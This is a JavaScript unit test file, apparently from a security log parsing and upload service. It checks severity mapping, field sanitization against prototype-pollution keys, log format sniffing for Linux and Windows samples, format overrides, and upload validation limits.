  assert.equal(mapSeverity('warning'), 'low');
  assert.equal(mapSeverity('verbose'), 'info');
  assert.equal(mapSeverity('6'), 'info');
  assert.equal(mapSeverity('2'), 'critical');
  assert.equal(mapSeverity('nonsense'), null);

  const fields = sanitizeFields({ ok: 'yes', __proto__: { x: 1 }, constructor: 'bad', long: 'x'.repeat(5000) });
  assert.equal(fields.ok, 'yes');
  assert.equal(Object.prototype.hasOwnProperty.call(fields, 'constructor'), false);
  assert.ok(fields.long.length <= 2049);
  const flat = flattenFields({ a: { b: { c: 1 } }, 'bad.key': undefined, keep: true });
  assert.equal(flat['a.b.c'], 1);
  assert.equal(flat.keep, true);
});

test('format sniffing identifies bundled sample formats correctly', async () => {
  const cases = [
    ['linux-auth.log', 'linux_auth'],
    ['linux-syslog.log', 'linux_syslog'],
    ['windows-security-events.json', 'windows_json'],
    ['windows-system-events.xml', 'windows_xml'],
    ['app-network.jsonl', 'jsonl'],
    ['generic-security.log', 'kv'],
    ['cloud-audit.csv', 'csv'],
  ];
  for (const [name, expected] of cases) {
    const sniffed = await sniffConcreteFormat(path.join(SAMPLES_DIR, name), name, { nowMs: REF_NOW });
    assert.equal(sniffed, expected, `${name} should sniff as ${expected}`);
  }
  // A Windows JSONL export with the .log extension is detected through JSON structure.
  const winLog = writeFixture(fixtureDir, 'windows-export.log', `${JSON.stringify({ EventID: 4624, TimeCreated: '2026-12-28T02:31:02Z', ProviderName: 'Microsoft-Windows-Security-Auditing', Computer: 'DC-01', EventData: { TargetUserName: 'alice' } })}\n${JSON.stringify({ EventID: 4634, TimeCreated: '2026-12-28T02:35:02Z', ProviderName: 'Microsoft-Windows-Security-Auditing', Computer: 'DC-01', EventData: { TargetUserName: 'alice' } })}\n`);
  assert.equal(await sniffConcreteFormat(winLog, 'windows-export.log', { nowMs: REF_NOW }), 'windows_jsonl');
  const parsed = await collect(parseFile(winLog, 'windows_jsonl', { nowMs: REF_NOW }));
  assert.equal(parsed.length, 2);
  assert.equal(parsed[0].event.action, 'windows_logon_success');
});

test('resolveFormat applies overrides and rejects mismatches', () => {
  assert.equal(resolveFormat('auto', 'linux_auth', 'a.log'), 'linux_auth');
  assert.equal(resolveFormat('linux_syslog', 'linux_auth', 'auth.log'), 'linux_syslog');
  assert.equal(resolveFormat('json', 'windows_jsonl', 'win.jsonl'), 'jsonl');
  assert.equal(resolveFormat('windows_event', 'windows_xml', 'x.xml'), 'windows_xml');
  assert.equal(resolveFormat('windows_event', 'kv', 'win.json'), 'windows_json');
  assert.equal(resolveFormat('windows_event', 'kv', 'win.xml'), 'windows_xml');
  assert.equal(resolveFormat('generic_text', 'csv', 'a.csv'), 'csv');
  assert.equal(resolveFormat('generic_text', 'linux_syslog', 'a.log'), 'kv');
  assert.throws(() => resolveFormat('windows_event', 'kv', 'notes.log'), (err) => err.code === 'FORMAT_MISMATCH' && err.status === 422);
  assert.throws(() => resolveFormat('excel', 'csv', 'a.csv'), (err) => err.code === 'UNSUPPORTED_FORMAT' && err.status === 422);
});

test('validateUploadedFile enforces extension, emptiness, and size limits', async () => {
  const config = { maxUploadBytes: 1024 };
  await assert.doesNotReject(() => validateUploadedFile('ignored', 'auth.log', 100, config));
  for (const ext of ALLOWED_EXTENSIONS) {
    await assert.doesNotReject(() => validateUploadedFile('ignored', `file${ext}`, 10, config));
  }
  await assert.rejects(() => validateUploadedFile('ignored', '', 10, config), (err) => err.code === 'MISSING_FILENAME');
  await assert.rejects(() => validateUploadedFile('ignored', 'payload.exe', 10, config), (err) => err.code === 'UNSUPPORTED_EXTENSION' && err.status === 422);
  await assert.rejects(() => validateUploadedFile('ignored', 'page.html', 10, config), (err) => err.code === 'UNSUPPORTED_EXTENSION');
  await assert.rejects(() => validateUploadedFile('ignored', 'empty.log', 0, config), (err) => err.code === 'EMPTY_FILE');
  await assert.rejects(() => validateUploadedFile('ignored', 'big.log', 2048, config), (err) => err.code === 'FILE_TOO_LARGE' && err.status === 413);
  await assert.rejects(() => validateUploadedFile('ignored', 'UPPER.LOG', 5024, { maxUploadBytes: 5000 }), (err) => err.code === 'FILE_TOO_LARGE');
});
